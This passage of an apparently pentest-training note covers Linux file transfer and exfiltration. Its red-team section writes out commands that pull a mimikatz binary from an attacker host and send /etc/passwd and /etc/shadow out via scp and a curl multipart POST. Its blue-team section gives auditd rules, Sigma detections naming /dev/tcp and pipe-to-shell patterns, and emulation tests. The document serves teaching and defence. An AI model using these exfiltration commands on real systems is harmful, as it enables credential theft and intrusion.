      <div style="color: #a5c5dc; margin-top: 4px;">Use native <code>scp</code> client to ingest tools from Pwnbox or exfiltrate target data directly to attack infrastructure.</div>
    </div>
  </div>
</div>

### Attacker Infrastructure: Ephemeral Transfer Daemon Setup

> [!red-team] SSH_INFRASTRUCTURE // PWNBOX SSH SERVICE ORCHESTRATION
> ```bash
> # 1. Enable and start OpenSSH daemon on attack host
> sudo systemctl enable ssh
> sudo systemctl start ssh
> 
> # 2. Confirm SSH listening state on TCP port 22
> sudo netstat -lnpt | grep ':22'
> # Proto Recv-Q Send-Q Local Address  Foreign Address State   PID/Program name
> # tcp        0      0 0.0.0.0:22     0.0.0.0:*       LISTEN  1248/sshd
> ```

### Target Execution: Ingress Download & Egress Exfiltration via SCP

> [!red-team] SCP_OPERATIONS // SECURE INGRESS & EXFILTRATION
> ```bash
> # Download tool from attack machine into current working directory
> scp dropuser@10.10.14.X:/opt/tools/mimikatz_linux.elf .
> 
> # Exfiltrate sensitive target artifacts (/etc/passwd & /etc/shadow) to attacker storage
> scp /etc/passwd /etc/shadow dropuser@10.10.14.X:/home/dropuser/loot/
> ```

---

## 📤 Adversary Exfiltration & Tactical Upload Operations

Exfiltrating harvested credential databases (`/etc/shadow`), private SSH keys, and source code repositories requires robust outbound transport channels capable of evading network egress filters.

<!-- HOLOGRAPHIC UPLOAD RADAR COMPONENT -->
<div class="holo-glass-container holo-red-accent holo-grid-bg" style="margin: 18px 0;">
  <div class="holo-shimmer-top"></div>
  <div style="display: flex; justify-content: space-between; align-items: center; border-bottom: 1px solid rgba(255, 0, 85, 0.35); padding-bottom: 8px; margin-bottom: 12px;">
    <span style="color: #ff0055; font-weight: bold; font-size: 12px;">📤 LINUX DATA EXFILTRATION &amp; UPLOAD RADAR</span>
    <span class="holo-badge holo-badge-red">DATA STAGING &amp; EGRESS</span>
  </div>
  <div style="display: grid; grid-template-columns: repeat(3, 1fr); gap: 10px; font-size: 11px;">
    <div class="holo-subpanel" style="border-top: 2px solid #00f0ff;">
      <div style="color: #00f0ff; font-weight: bold;">HTTPS MULTIPART POST</div>
      <div style="color: #a5c5dc; margin-top: 2px;">Python <code>uploadserver</code> with custom TLS certificates.</div>
    </div>
    <div class="holo-subpanel" style="border-top: 2px solid #ffd700;">
      <div style="color: #ffd700; font-weight: bold;">AD-HOC INTERPRETERS</div>
      <div style="color: #a5c5dc; margin-top: 2px;">Temporary micro-servers (Python, PHP, Ruby).</div>
    </div>
    <div class="holo-subpanel" style="border-top: 2px solid #00ff66;">
      <div style="color: #00ff66; font-weight: bold;">SSH TUNNELING</div>
      <div style="color: #a5c5dc; margin-top: 2px;">Encrypted scp outbound over permitted TCP 22.</div>
    </div>
  </div>
</div>

### 1. Encrypted HTTPS Multipart Form Upload (`uploadserver` & `curl`)
Standard Python `http.server` does not support file upload operations by default. The extended `uploadserver` module combined with an ephemeral self-signed SSL certificate provides an encrypted file upload endpoint:

> [!red-team] ATTACKER_HTTPS_LISTENER // ENCRYPTED UPLOADSERVER SETUP
> ```bash
> # 1. Install extended upload server
> sudo python3 -m pip install uploadserver
> 
> # 2. Generate ephemeral self-signed SSL/TLS certificate
> openssl req -x509 -out server.pem -keyout server.pem -newkey rsa:2048 -nodes -sha256 -subj '/CN=update.corp.local'
> 
> # 3. Launch HTTPS upload listener on port 443
> sudo python3 -m uploadserver 443 --server-certificate server.pem
> # Serving HTTPS on 0.0.0.0 port 443 (File upload available at /upload)
> ```

> [!red-team] TARGET_CURL_UPLOAD // MULTIPART EXFILTRATION COMMAND
> ```bash
> # Upload multiple sensitive configuration and credential files in a single encrypted POST
> curl -X POST https://10.10.14.X/upload \
>      -F 'files=@/etc/passwd' \
>      -F 'files=@/etc/shadow' \
>      -F 'files=@/etc/network/interfaces' \
>      --insecure
> ```

---

### 2. Ad-Hoc Micro Web Servers for Outbound Data Harvesting
When target hosts permit inbound probing from the attacker's network, adversaries spawn lightweight single-line web servers to expose local directories:

> [!red-team] ADHOC_LISTENERS // MULTI-LANGUAGE WEB DAEMON CHEATSHEET
> ```bash
> # Python 3.x Standard HTTP Server
> python3 -m http.server 8000
> 
> # Legacy Python 2.7 SimpleHTTPServer
> python2.7 -m SimpleHTTPServer 8000
> 
> # PHP Built-in Web Server
> php -S 0.0.0.0:8000
> 
> # Ruby Built-in WEBrick Daemon
> ruby -run -ehttpd . -p8000
> ```

> [!red-team] ATTACKER_RETRIEVAL // HARVESTING ARTIFACTS VIA WGET
> ```bash
> # Pwnbox: Pull staged loot from target machine
> wget -r -np http://10.129.86.90:8000/loot/ -P ./harvested_data/
> ```

</div>

---

# 🔵 SECTION 02: BLUE TEAM DETECTION & PURPLE TEAM DEFENSE MATRIX

<div class="blue-team-section">

<div class="hud-grid" style="margin: 20px 0;">
  <div class="hud-card" style="border-left: 3px solid #00f0ff;">
    <div class="hud-label">LINUX AUDITD SUBSYSTEM</div>
    <div class="hud-value" style="color: #00f0ff; font-size: 12px;">EXECVE &amp; CONNECT SYSCALLS</div>
    <div style="font-size: 10px; color: #627d98; margin-top: 4px;">Tracks <code>curl | bash</code> and <code>/dev/tcp</code> sockets</div>
  </div>
  <div class="hud-card" style="border-left: 3px solid #ff0055;">
    <div class="hud-label">SYSMON FOR LINUX</div>
    <div class="hud-value" style="color: #ff0055; font-size: 12px;">EVENT ID 1 &amp; EVENT ID 3</div>
    <div style="font-size: 10px; color: #627d98; margin-top: 4px;">Flags network connects by web CLI tools</div>
  </div>
  <div class="hud-card" style="border-left: 3px solid #00ff66;">
    <div class="hud-label">KERNEL EBPF TRACING</div>
    <div class="hud-value" style="color: #00ff66; font-size: 12px;">PROCESS LINEAGE &amp; FD TRACK</div>
    <div style="font-size: 10px; color: #627d98; margin-top: 4px;">Detects <code>memfd_create</code> fileless execution</div>
  </div>
  <div class="hud-card" style="border-left: 3px solid #b026ff;">
    <div class="hud-label">PURPLE VALIDATION</div>
    <div class="hud-value" style="color: #b026ff; font-size: 12px;">ATOMIC TEST T1105</div>
    <div style="font-size: 10px; color: #627d98; margin-top: 4px;">Controlled Linux ingress emulation suite</div>
  </div>
</div>

---

## 🔍 Forensic Artifacts & Kernel Detection Telemetry

### 1. Linux Audit Daemon (`auditd`) Rule Engineering
Deploy targeted kernel audit rules in `/etc/audit/rules.d/99-file-transfer.rules` to capture living-off-the-land file ingestion and socket creation:

> [!blue-team] AUDITD_RULES // KERNEL SYSCALL MONITORING CONFIGURATION
> ```ini
> # Monitor process execution of ubiquitous file transfer utilities
> -a always,exit -F arch=b64 -S execve -F exe=/usr/bin/curl -k file_transfer_ingress
> -a always,exit -F arch=b64 -S execve -F exe=/usr/bin/wget -k file_transfer_ingress
> -a always,exit -F arch=b64 -S execve -F exe=/usr/bin/scp -k file_transfer_ingress
> -a always,exit -F arch=b64 -S execve -F exe=/usr/bin/base64 -k file_transfer_encoding
> 
> # Track write operations in volatile temporary storage directories
> -w /dev/shm/ -p wxa -k suspicious_ramdisk_write
> -w /tmp/ -p wxa -k suspicious_tmp_write
> 
> # Detect network socket creation by shell interpreters
> -a always,exit -F arch=b64 -S connect -F exe=/usr/bin/bash -k bash_direct_network_socket
> ```

### 2. Sysmon for Linux Telemetry Parsing
Sysmon on Linux generates structured XML/JSON events logged to syslog/journald:

> [!blue-team] SYSMON_LINUX_TELEMETRY // EVENT ID 1 PROCESS CREATION WITH PIPE LINEAGE
> ```json
> {
>   "Event": {
>     "System": {
>       "Provider": { "Name": "Linux-Sysmon" },
>       "EventID": 1,
>       "Task": 1,
>       "TimeCreated": { "SystemTime": "2026-11-05T09:42:15.120Z" }
>     },
>     "EventData": {
>       "RuleName": "FilelessScriptExecution",
>       "UtcTime": "2026-11-05 09:42:15.120",
>       "ProcessId": 4819,
>       "Image": "/usr/bin/bash",
>       "CommandLine": "bash",
>       "CurrentDirectory": "/var/www/html",
>       "User": "www-data",
>       "ParentImage": "/usr/bin/curl",
>       "ParentCommandLine": "curl -s https://raw.githubusercontent.com/rebootuser/LinEnum/master/LinEnum.sh",
>       "IntegrityLevel": "Standard"
>     }
>   }
> }
> ```

---

## 🛡️ Production Sigma Rules for Threat Hunting

### Sigma Rule 01: Linux Ingress File Download via cURL or Wget

> [!blue-team] SIGMA_DETECTION // RULE 01: INGRESS TOOL TRANSFER VIA CURL / WGET
> ```yaml
> title: Linux Ingress File Transfer via Curl or Wget
> id: 3a91b4c2-7e4a-4d22-b432-15d886915b02
> status: production
> description: Detects file download operations using curl or wget targeting suspicious staging directories or with hidden/insecure flags.
> references:
>     - https://attack.mitre.org/techniques/T1105/
>     - https://gtfobins.github.io/
> tags:
>     - attack.t1105
>     - attack.command_and_control
> logsource:
>     category: process_creation
>     product: linux
> detection:
>     selection_tools:
>         Image|endswith:
>             - '/curl'
>             - '/wget'
>     selection_flags:
>         CommandLine|contains:
>             - ' -O '
>             - ' -o '
>             - ' -qO-'
>             - ' --no-check-certificate'
>             - ' -k '
>             - ' --insecure'
>     selection_destinations:
>         CommandLine|contains:
>             - '/dev/shm/'
>             - '/tmp/'
>             - '/var/tmp/'
>     condition: selection_tools and (selection_flags or selection_destinations)
> falsepositives:
>     - Legitimate Linux package management scripts and system automation jobs
> level: medium
> ```

---

### Sigma Rule 02: Linux Fileless Execution via Pipe to Shell or Interpreter

> [!blue-team] SIGMA_DETECTION // RULE 02: FILELESS PIPE TO SHELL / INTERPRETER
> ```yaml
> title: Linux In-Memory Web Download Piped to Shell
> id: 7e2b10ca-51d8-4f81-9b16-93f11c75c888
> status: production
> description: Detects command lines where web transfer tools (curl, wget) pipe payload output directly into a shell interpreter (bash, sh, python).
> references:
>     - https://attack.mitre.org/techniques/T1059.004/
>     - https://attack.mitre.org/techniques/T1105/
> tags:
>     - attack.execution
>     - attack.t1059.004
>     - attack.t1105
> logsource:
>     category: process_creation
>     product: linux
> detection:
>     selection_parent:
>         ParentImage|endswith:
>             - '/curl'
>             - '/wget'
>     selection_child:
>         Image|endswith:
>             - '/bash'
>             - '/sh'
>             - '/dash'
>             - '/python'
>             - '/python2'
>             - '/python3'
>             - '/perl'
>             - '/ruby'
>     condition: selection_parent and selection_child
> falsepositives:
>     - Third-party installer scripts (e.g. rustup, nvm, k3s installation scripts)
> level: high
> ```

---

### Sigma Rule 03: Linux Bash Direct Network Socket Invocations (`/dev/tcp`)

> [!blue-team] SIGMA_DETECTION // RULE 03: BASH /DEV/TCP PSEUDO-DEVICE REDIRECTION
> ```yaml
> title: Bash Built-In /dev/tcp Pseudo-Device Network Connection
> id: 4b182a93-ef12-4822-9a72-8824df9021a1
> status: production
> description: Detects command lines leveraging Bash built-in /dev/tcp network redirection for socket connections, file downloads, or reverse shells.
> references:
>     - https://attack.mitre.org/techniques/T1059.004/
>     - https://attack.mitre.org/techniques/T1105/
> tags:
>     - attack.execution
>     - attack.command_and_control
>     - attack.t1059.004
> logsource:
>     category: process_creation
>     product: linux
> detection:
>     selection:
>         CommandLine|contains:
>             - '/dev/tcp/'
>             - '/dev/udp/'
>     condition: selection
> falsepositives:
>     - Highly rare custom administrator network diagnostic scripts
> level: critical
> ```

---

### Sigma Rule 04: Linux Sensitive File Exfiltration via HTTPS Multipart POST

> [!blue-team] SIGMA_DETECTION // RULE 04: LINUX MULTIPART SENSITIVE FILE EXFILTRATION
> ```yaml
> title: Linux Curl Sensitive File Upload via HTTP POST
> id: 9f91e429-1a05-4f48-a89e-46f5d8172909
> status: production
> description: Detects curl invoking HTTP POST multipart form-data uploads (-F) targeting sensitive Linux system or credential files.
> references:
>     - https://attack.mitre.org/techniques/T1048.003/
>     - https://attack.mitre.org/techniques/T1003.008/
> tags:
>     - attack.exfiltration
>     - attack.credential_access
>     - attack.t1048.003
> logsource:
>     category: process_creation
>     product: linux
> detection:
>     selection_cmd:
>         Image|endswith: '/curl'
>         CommandLine|contains:
>             - ' -X POST'
>             - ' -F '
>             - ' --form '
>     selection_files:
>         CommandLine|contains:
>             - '@/etc/passwd'
>             - '@/etc/shadow'
>             - '@/etc/sudoers'
>             - '@/root/'
>             - '@~/.ssh/'
>             - '@/etc/network/'
>     condition: selection_cmd and selection_files
> falsepositives:
>     - Legitimate centralized identity management or backup agents (tune by user context)
> level: critical
> ```

---

### Sigma Rule 05: Suspicious Ad-Hoc Web Server Spawning

> [!blue-team] SIGMA_DETECTION // RULE 05: AD-HOC INTERPRETER WEB SERVER SPAWNED
> ```yaml
> title: Ad-Hoc Web Server Spawning via Interpreters
> id: c382a1b9-7e4a-4c22-b432-65d886915b05
> status: production
> description: Detects the execution of Python, PHP, or Ruby one-liners spawning temporary ad-hoc HTTP servers on non-standard ports.
> references:
>     - https://attack.mitre.org/techniques/T1105/
>     - https://attack.mitre.org/techniques/T1048/
> tags:
>     - attack.command_and_control
>     - attack.exfiltration
>     - attack.t1105
> logsource:
>     category: process_creation
>     product: linux
> detection:
>     selection_python:
>         Image|endswith:
>             - '/python'
>             - '/python2'
>             - '/python3'
>         CommandLine|contains:
>             - 'http.server'
>             - 'SimpleHTTPServer'
>             - 'uploadserver'
>     selection_php:
>         Image|endswith: '/php'
>         CommandLine|contains: ' -S '
>     selection_ruby:
>         Image|endswith: '/ruby'
>         CommandLine|contains: 'httpd'
>     condition: selection_python or selection_php or selection_ruby
> falsepositives:
>     - Local software developers prototyping web services in sandbox environments
> level: high
> ```

---

## 💜 Purple Team Adversary Emulation & Verification Runbook

Validate your organization's Linux endpoint detection posture by executing controlled Atomic Red Team tests against monitored staging hosts:

<!-- HOLOGRAPHIC PURPLE TEAM EMULATION MATRIX -->
<div class="holo-glass-container holo-purple-accent holo-grid-bg" style="margin: 20px 0;">
  <div class="holo-shimmer-top"></div>
  <div style="display: flex; justify-content: space-between; align-items: center; border-bottom: 1px solid rgba(176, 38, 255, 0.4); padding-bottom: 8px; margin-bottom: 14px;">
    <span style="color: #b026ff; font-weight: bold; font-size: 13px; letter-spacing: 0.8px;">💜 PURPLE TEAM ATOMIC VERIFICATION MATRIX // LINUX FILE TRANSFER</span>
    <span class="holo-badge holo-badge-purple">8-POINT COMPLIANCE VERIFICATION</span>
  </div>
  
  <div style="overflow-x: auto;">
    <table style="width: 100%; border-collapse: collapse; font-size: 11px; font-family: var(--font-monospace, monospace);">
      <thead>
        <tr style="border-bottom: 2px solid rgba(176, 38, 255, 0.4); color: #e0f7f6; background: rgba(176, 38, 255, 0.08);">
          <th style="padding: 10px; text-align: left;">TEST ID</th>
          <th style="padding: 10px; text-align: left;">MITRE TECHNIQUE</th>
          <th style="padding: 10px; text-align: left;">ATOMIC EMULATION COMMAND</th>
          <th style="padding: 10px; text-align: left;">EXPECTED DETECTION SIGNAL</th>
          <th style="padding: 10px; text-align: center;">AUDIT LOG</th>
        </tr>
      </thead>
      <tbody>
        <tr style="border-bottom: 1px solid rgba(255, 255, 255, 0.06);">
          <td style="padding: 10px; color: #ff0055; font-weight: bold;">ART-LNX-T1105-01</td>
          <td style="padding: 10px; color: #00f0ff;">cURL Ingress to /dev/shm</td>
          <td style="padding: 10px;"><code>curl -s -k http://127.0.0.1/test.sh -o /dev/shm/test.sh</code></td>
          <td style="padding: 10px; color: #00ff66;">Sigma <code>lnx_ingress_curl_wget</code> Alert</td>
          <td style="padding: 10px; text-align: center;"><span class="holo-badge holo-badge-cyan">Sysmon 1 / auditd</span></td>
        </tr>
        <tr style="border-bottom: 1px solid rgba(255, 255, 255, 0.06); background: rgba(255, 255, 255, 0.02);">
          <td style="padding: 10px; color: #ff0055; font-weight: bold;">ART-LNX-T1059-01</td>
          <td style="padding: 10px; color: #00f0ff;">In-Memory Curl Pipe to Bash</td>
          <td style="padding: 10px;"><code>curl -s http://127.0.0.1/test.sh | bash</code></td>
          <td style="padding: 10px; color: #00ff66;">Sigma <code>lnx_fileless_pipe_execution</code> Alert</td>
          <td style="padding: 10px; text-align: center;"><span class="holo-badge holo-badge-purple">Sysmon EID 1</span></td>
        </tr>
        <tr style="border-bottom: 1px solid rgba(255, 255, 255, 0.06);">
          <td style="padding: 10px; color: #ff0055; font-weight: bold;">ART-LNX-T1059-02</td>
          <td style="padding: 10px; color: #00f0ff;">Wget Silent Pipe to Python</td>
          <td style="padding: 10px;"><code>wget -qO- http://127.0.0.1/test.py | python3</code></td>
          <td style="padding: 10px; color: #00ff66;">Interpreter Lineage Pipe Anomaly</td>
          <td style="padding: 10px; text-align: center;"><span class="holo-badge holo-badge-purple">auditd execve</span></td>
        </tr>
        <tr style="border-bottom: 1px solid rgba(255, 255, 255, 0.06); background: rgba(255, 255, 255, 0.02);">
          <td style="padding: 10px; color: #ff0055; font-weight: bold;">ART-LNX-T1105-02</td>
          <td style="padding: 10px; color: #00f0ff;">Bash Built-In /dev/tcp Ingress</td>
          <td style="padding: 10px;"><code>bash -c 'exec 3<>/dev/tcp/127.0.0.1/80; echo -e "GET / HTTP/1.0\r\n\r\n">&3; cat <&3'</code></td>
          <td style="padding: 10px; color: #00ff66;">Sigma <code>lnx_bash_dev_tcp</code> Alert</td>
          <td style="padding: 10px; text-align: center;"><span class="holo-badge holo-badge-cyan">auditd connect</span></td>
        </tr>
        <tr style="border-bottom: 1px solid rgba(255, 255, 255, 0.06);">
          <td style="padding: 10px; color: #ff0055; font-weight: bold;">ART-LNX-T1048-01</td>
          <td style="padding: 10px; color: #00f0ff;">Encrypted SCP Outbound Transfer</td>
          <td style="padding: 10px;"><code>scp -P 22 /etc/hosts user@127.0.0.1:/tmp/</code></td>
          <td style="padding: 10px; color: #00ff66;">SSH Outbound Session Audit Event</td>
          <td style="padding: 10px; text-align: center;"><span class="holo-badge holo-badge-amber">Sysmon EID 3</span></td>
        </tr>
        <tr style="border-bottom: 1px solid rgba(255, 255, 255, 0.06); background: rgba(255, 255, 255, 0.02);">
          <td style="padding: 10px; color: #ff0055; font-weight: bold;">ART-LNX-T1048-02</td>
          <td style="padding: 10px; color: #00f0ff;">Curl Multipart POST Exfiltration</td>
          <td style="padding: 10px;"><code>curl -X POST http://127.0.0.1:8000/ -F 'files=@/etc/passwd'</code></td>
          <td style="padding: 10px; color: #00ff66;">Sigma <code>lnx_curl_sensitive_file_upload</code> Alert</td>
          <td style="padding: 10px; text-align: center;"><span class="holo-badge holo-badge-red">Sysmon EID 1</span></td>
        </tr>
        <tr style="border-bottom: 1px solid rgba(255, 255, 255, 0.06);">
          <td style="padding: 10px; color: #ff0055; font-weight: bold;">ART-LNX-T1105-03</td>
          <td style="padding: 10px; color: #00f0ff;">Ad-Hoc Python HTTP Listener</td>
          <td style="padding: 10px;"><code>python3 -m http.server 8000 &amp; sleep 2 &amp;&amp; kill $!</code></td>
          <td style="padding: 10px; color: #00ff66;">Sigma <code>lnx_adhoc_web_server</code> Alert</td>
          <td style="padding: 10px; text-align: center;"><span class="holo-badge holo-badge-purple">Sysmon EID 1</span></td>
        </tr>
        <tr>
          <td style="padding: 10px; color: #ff0055; font-weight: bold;">ART-LNX-T1048-03</td>
          <td style="padding: 10px; color: #00f0ff;">Base64 TTY Terminal Exfiltration</td>
          <td style="padding: 10px;"><code>cat /etc/passwd | base64 -w 0 | base64 -d &gt; /tmp/test_pw</code></td>
          <td style="padding: 10px; color: #00ff66;">Base64 Pipeline File Touch Alert</td>
          <td style="padding: 10px; text-align: center;"><span class="holo-badge holo-badge-cyan">auditd /tmp</span></td>
        </tr>
      </tbody>
    </table>
  </div>
</div>

---

## 🔒 Enterprise Linux Hardening & Defensive Control Plane

<!-- HOLOGRAPHIC BLUE TEAM HARDENING GRID -->
<div class="holo-glass-container holo-blue-accent holo-grid-bg" style="margin: 20px 0;">
  <div class="holo-shimmer-top"></div>
  <div style="display: flex; justify-content: space-between; align-items: center; border-bottom: 1px solid rgba(0, 229, 255, 0.35); padding-bottom: 8px; margin-bottom: 14px;">
    <span style="color: #00e5ff; font-weight: bold; font-size: 13px; letter-spacing: 0.8px;">🛡️ LINUX DEFENSIVE ARCHITECTURE &amp; ATTACK SURFACE REDUCTION</span>
    <span class="holo-badge holo-badge-cyan">DEFENSE-IN-DEPTH POLICY</span>
  </div>
  
  <div style="display: grid; grid-template-columns: repeat(auto-fit, minmax(240px, 1fr)); gap: 12px;">
    <div class="holo-subpanel" style="border-left: 3px solid #00f0ff;">
      <div style="color: #00f0ff; font-weight: bold; font-size: 11px;">1. NOEXEC MOUNT RESTRICTIONS</div>
      <div style="color: #a5c5dc; font-size: 10.5px; line-height: 1.5; margin-top: 4px;">
        Enforce <code>noexec,nosuid,nodev</code> mount options on all volatile writable storage partitions in <code>/etc/fstab</code>:
        <code style="display: block; margin-top: 4px; color: #ffd700;">tmpfs /dev/shm tmpfs defaults,noexec,nosuid,nodev 0 0</code>
      </div>
    </div>
    
    <div class="holo-subpanel" style="border-left: 3px solid #ff0055;">
      <div style="color: #ff0055; font-weight: bold; font-size: 11px;">2. APPARMOR / SELINUX PROFILING</div>
      <div style="color: #a5c5dc; font-size: 10.5px; line-height: 1.5; margin-top: 4px;">
        Deploy mandatory access control (MAC) confinement preventing web applications (e.g. <code>www-data</code>, <code>nginx</code>) from executing system shells, curl, or Python interpreters.
      </div>
    </div>
    
    <div class="holo-subpanel" style="border-left: 3px solid #00ff66;">
      <div style="color: #00ff66; font-weight: bold; font-size: 11px;">3. EGRESS FIREWALLING (IPTABLES / NFTABLES)</div>
      <div style="color: #a5c5dc; font-size: 10.5px; line-height: 1.5; margin-top: 4px;">
        Default-deny all outbound network traffic from production servers. Require all internet communication to route through an authenticated, TLS-inspecting proxy with user-agent verification.
      </div>
    </div>
    
    <div class="holo-subpanel" style="border-left: 3px solid #b026ff;">
      <div style="color: #b026ff; font-weight: bold; font-size: 11px;">4. GTFOBINS SUDOERS HARDENING</div>
      <div style="color: #a5c5dc; font-size: 10.5px; line-height: 1.5; margin-top: 4px;">
        Audit <code>/etc/sudoers</code> to guarantee unprivileged service accounts cannot execute <code>curl</code>, <code>wget</code>, <code>python</code>, or <code>base64</code> with elevated sudo privileges without password re-entry.
      </div>
    </div>
  </div>
</div>

</div>

---

## 🔗 Knowledge Graph Neural Connections

* **Parent Operational Domain:** [[Cyber Command Deck|The Codex]] / [[Offensive Security/Offensive Security|01 - Offensive Security]]
* **Windows Transfer Counterpart:** [[Offensive Security/File Transfer|Windows File Transfer Methods & Egress Bypass]]
* **Upstream Infiltration Shells:** [[Offensive Security/Types Of Shells|Types Of Shells]] | [[Offensive Security/Initial FootHold|Initial FootHold]]
* **Downstream Privilege Escalation:** [[Offensive Security/Privilege Escalation|Privilege Escalation]]
* **Threat Intelligence Dossier:** [[Threat Analyst/ARTEX - AI-Powered Intrusions, Cloud Compromise & Cyber Espionage|ARTEX Agentic Intrusions & Cloud Espionage]]
* **Incident Response & Forensic Triage:** [[00 - Incident Response]]
* **Central Attack Nexus:** [[Attack Surface Telemetry & Threat Defense Nexus]]
* **Design System Reference:** [[Tactical UI Library/Tactical UI Component Library|Tactical UI Component Library]]
* **Holographic Glassmorphic Engine:** [[Tactical UI Library/Holographic Cyber Operational Systems|Holographic Cyber Operational Systems]]